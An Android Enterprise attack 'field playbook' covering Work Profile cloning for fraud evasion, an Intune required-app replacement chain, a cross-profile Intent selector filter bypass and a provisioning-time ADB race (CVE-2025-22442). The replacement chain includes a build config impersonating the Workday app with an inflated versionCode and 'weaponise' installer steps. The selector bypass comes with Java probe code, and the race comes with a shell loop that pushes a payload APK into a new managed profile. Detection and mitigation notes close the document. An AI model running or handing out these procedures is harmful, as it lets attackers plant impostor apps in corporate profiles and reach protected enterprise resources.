# Android Enterprise Work Profile Attacks — Field Playbook

## Work Profile cloning as defense evasion

**When to use:** A controller app on a personal profile needs to place a payload inside a managed Work Profile, so the payload's install telemetry and state don't line up with the device the fraud system already flagged.

**Facts to hold:**
- A Work Profile is a secondary Android user with its own UID namespace and `/data/user/<id>` app data.
- Package state (installed/enabled/suspended) is per user; APK code path and signing identity stay device-wide under Package Manager.
- Cloning does not defeat controls scoped to device-wide identity; it defeats controls scoped to one Android user/profile.

**Triage a repackaged profile cloner (checklist):**

| Indicator | What to look for |
|---|---|
| Caller-signature checks | Removed from cross-profile intent handlers |
| Export surface | Provisioning / clone / clone-enumeration / arbitrary-app-launch components exported without signature-level permission |
| File exchange | Broadened so any same-profile caller gets read/write |
| Setup friction | Sideloading permitted, one-prompt profile consent, settings UI removed |
| Stealth | Launcher icon suppressed but document provider still discoverable |
| C2 shape | Accepts server address, auth token, target package from a separate controller app |

**Actions:**
1. Split model: controller owns C2, package discovery, delivery, UI control; cloner owns profile provisioning and app operations.
2. Note that a server-side authorization step is not a boundary when the token originates from attacker infrastructure.
3. Distinguish from app-level virtualization (host loads guest APK in host process/UID) — no secondary Android user is created there.

**Static triage:**

```
apkanalyzer manifest print controller.apk > controller-manifest.xml
apkanalyzer manifest print cloner.apk > cloner-manifest.xml
rg -n 'QUERY_ALL_PACKAGES' controller-manifest.xml
```

Look for `<queries>` entries naming the expected cloner package; `QUERY_ALL_PACKAGES` plus branches for clone-prefixed package names are strong relationship indicators.

**Dynamic triage:**

```
adb shell pm list users
adb shell dumpsys device_policy

export WORK_USER_ID=10
adb shell pm list packages --user "$WORK_USER_ID" -f
adb shell dumpsys package com.suspect.cloner
```

Profile provisioning uses `ACTION_PROVISION_MANAGED_PROFILE`; the result is visible as a separate user even if the cloner ships no launcher activity.

**Detection signals:** unexpected managed profile on a consumer device; sparse new profile containing only a sensitive app; same banking package present in multiple profiles; profile creation immediately after a sideloaded controller gained Accessibility or device-admin rights. Correlate across Android user IDs.

---

## Required-app replacement chain (Intune)

**When to use:** The target is an Intune personally-owned Work Profile (BYOD) with an app assigned **Required**, and you can briefly attach ADB to an unlocked device.

**Preconditions:**
- Intune enrollment, Work Profile, target app assigned as Required.
- Temporary physical access to an unlocked device; Developer Options + USB debugging enabled; accepted ADB authorization.
- Known package name of a required app.
- A versionCode higher than the managed Google Play release.
- Observed on Android 13 and Android 16 test devices (report dated August 2025). **Not a generic Android rule** — reproduce on the exact OEM build, Play Store build, and management mode.
- Signature mismatch at any stage aborts the chain; matching package name + higher version alone does not normally bypass APK signature checks.

**Chain:**
1. Android Studio submits an install-for-all-users request for an APK whose package name matches an Intune-required Work Profile app.
2. Request installs the attacker package in the unrestricted personal user; on tested devices it also removes the legitimate package from the Work Profile before policy blocks the direct install there.
3. Intune notices the required package is absent and asks the Work Profile Play Store (Finsky) to restore it.
4. Tested Finsky build selects the locally submitted candidate because its versionCode is higher than the managed Google Play release; attacker APK is installed in the Work Profile.

> The Finsky internal selection path and the temporary storage location were inferred from notifications and timing, not demonstrated. Treat as a working explanation, not a proven implementation contract.

**Actions — build the payload:**

```
android {
namespace = "com.workday.workdroidapp"
defaultConfig {
applicationId = "com.workday.workdroidapp"
versionCode = 900000004
versionName = "900000004.0"
}
}
```

**Actions — recon and evidence collection:**

```
adb shell pm list users
adb shell getprop ro.build.version.release
adb shell getprop ro.build.version.security_patch

WORK_USER=10
PKG=com.workday.workdroidapp
adb shell pm list packages --user "$WORK_USER" | grep -F "$PKG"
adb shell dumpsys package "$PKG" | grep -E 'versionCode=|User [0-9]+:'
```

Do not assume the Work Profile is user 1; 10 and 11 are common.

**Actions — confirm the policy blocks direct install:**

```
adb install --user "$WORK_USER" payload.apk
# Expected on a restricted profile: SecurityException or INSTALL_FAILED_USER_RESTRICTED
```

**Actions — collect baselines before testing:**

```
adb shell dumpsys user > users-before.txt
adb shell dumpsys package "$PKG" > package-before.txt
apksigner verify --print-certs payload.apk
adb logcat -c
adb logcat -v time | grep -Ei 'PackageManager|Finsky|DevicePolicy|ManagedProvisioning'
```

`dumpsys user` exposes effective user restrictions; `dumpsys package` shows per-user package state.

**Actions — weaponise the multi-user installer:**
1. In Android Studio, open the app Run/Debug configuration and select **Install for all users** (menu position varies by version). This is separate from instant-app deployment.
2. Build the test APK with the required app's package name and the inflated versionCode.
3. Run the configuration with the device attached.
4. Keep logcat running. On a vulnerable combination the immediate Work Profile install is denied but the legitimate required app disappears.
5. Wait for the Work Profile Play Store notification — reported repair interval roughly 1–10 minutes.

**Actions — verify per user (do not rely on the launcher icon):**

```
adb shell pm list packages --user 0 | grep -F "$PKG"
adb shell pm list packages --user "$WORK_USER" | grep -F "$PKG"
adb shell pm path --user "$WORK_USER" "$PKG"
adb shell dumpsys package "$PKG" | grep -E 'versionCode=|installerPackageName|User [0-9]+:'
```

**Actions — controls:**
1. Same APK with a lower versionCode.
2. Same APK against a non-required package.
These distinguish the managed-Play repair path from a generic multi-user install mistake.

---

## Cross-profile selector validation mismatch

**When to use:** Testing a device policy controller (DPC) whose cross-profile activity intent filters are meant to permit only specific actions from work to personal.

**Preconditions:**
- Affected Android build: `IntentForwarderActivity` checked only the Intent's *selector* against the permitted filter, not the underlying Intent's action/extras.
- Lab DPC permitting `com.example.lab.ALLOWED` from work → personal, not `com.example.lab.DENIED`.
- An exported test Activity matching ALLOWED only, installed in the personal profile.
- Direction flag for this path is `FLAG_PARENT_CAN_ACCESS_MANAGED`; reverse the direction only if the corresponding policy allows it.

**Probe code (work-profile Activity):**

```
Intent base = new Intent("com.example.lab.DENIED");
base.putExtra("probe", "work-to-personal");
base.setSelector(new Intent("com.example.lab.ALLOWED"));
startActivity(base);
```

The receiving Activity should log `getIntent().getAction()` and the probe extra.

**Actions:**
1. Deploy the exported ALLOWED-only test Activity in the personal profile.
2. Send the selector-bearing probe from the work profile.
3. Run controls: blocked base Intent without a selector; allowed Intent alone.
4. Vulnerable build: only the selector-bearing request delivers DENIED to the personal test Activity. Corrected build rejects it too (AOSP fixed both framework and modular Intent Resolver paths to check both Intents).

**Scope limits:** this is an activity-filter bypass — not a way to call unexported components, evade the target app's own authorization, or read another app's private files.

**Before using a real receiver:** map its exported Intent entry points and inspect any Intent-forwarding sink separately.

---

## Provisioning-time ADB race

**When to use:** You control the enrollment flow and ADB was authorized before enrollment — you can install into a managed profile during the window before debugging restrictions apply.

**Preconditions:** CVE-2025-22442 — a race where the new managed profile exists before the effective debugging restriction protects it. ADB already authorized; attacker controls enrollment. No package impersonation required.

**Actions — race loop (adapt the profile label for device language/OEM):**

```
APK=payload.apk
while :; do
WORK_USER=$(adb shell pm list users |
sed -n 's/.*UserInfo{\([0-9][0-9]*\):Work profile.*/\1/p' | tr -d '\r')
[ -n "$WORK_USER" ] &&
adb install --user "$WORK_USER" "$APK" && break
sleep 0.25
done
```

**Actions — scope checks:**
1. The race only applies while the profile is being provisioned. After the DPC applies `DISALLOW_DEBUGGING_FEATURES`, the same `adb install --user` request must fail — verify that.
2. The AOSP hardening adds `DISALLOW_DEBUGGING_FEATURES` by default for managed profiles, but deliberately removes it for profiles whose owner is provisioned through ADB (CTS/development flows).
3. **Do not validate the fix using an ADB-created Test DPC profile** — that exercises the exception, not the enterprise path.
4. A 2025-04-01-or-newer patch string is not sufficient evidence the OEM build closes the window: in February 2026 Android documentation removed CVE-2025-22442 from the April 2025 bulletin. Verify a real EMM-created profile rejects the loop from the moment its user ID becomes visible.

---

## Impact validation

**When to use:** A payload is present in the Work Profile and you need to state what it can actually reach. Android UID isolation still applies — presence in the profile grants no access to other apps' private directories.

| Trust boundary | What to check |
|---|---|
| Intent / provider | Exported components, implicit Intents, URI grants, workflows that send documents to the replaced package |
| Per-app VPN | Replacement of a package selected for Microsoft Tunnel per-app VPN made the attacker process eligible for that route; confirm with a harmless internal test endpoint (VPN assignment and identity checks vary by deployment) |
| MDM compliance | Does the MDM check only presence and version, or also Play provenance, signing certificate, Play Integrity, app-specific auth? |
| Lifecycle | Deleting the payload, syncing policy, rebooting, and removing the Work Profile are four separate tests — do not claim guaranteed persistence; a later repair may select the legitimate Play build once the local candidate is gone |

---

## Detection and mitigation

**Detection:**
- Compare reported package versions and signing certificates against the approved release; alert on unexpected high version codes and on packages whose installer or provenance changes.
- Capture app inventory immediately after enrollment — this surfaces APKs inserted during the provisioning race.

**Mitigation / acceptance testing:**
- Test the exact supported enrollment method and OEM image; require a negative ADB installation test as acceptance criteria rather than trusting the security patch string.
- Where operationally possible, assign sensitive apps as **Available** instead of **Required** until the required-app repair behaviour is verified — this removes the auto-repair trigger used by the Intune chain.
- Do not map a high-value per-app VPN by package name alone; add application-layer authentication plus device/app integrity checks.
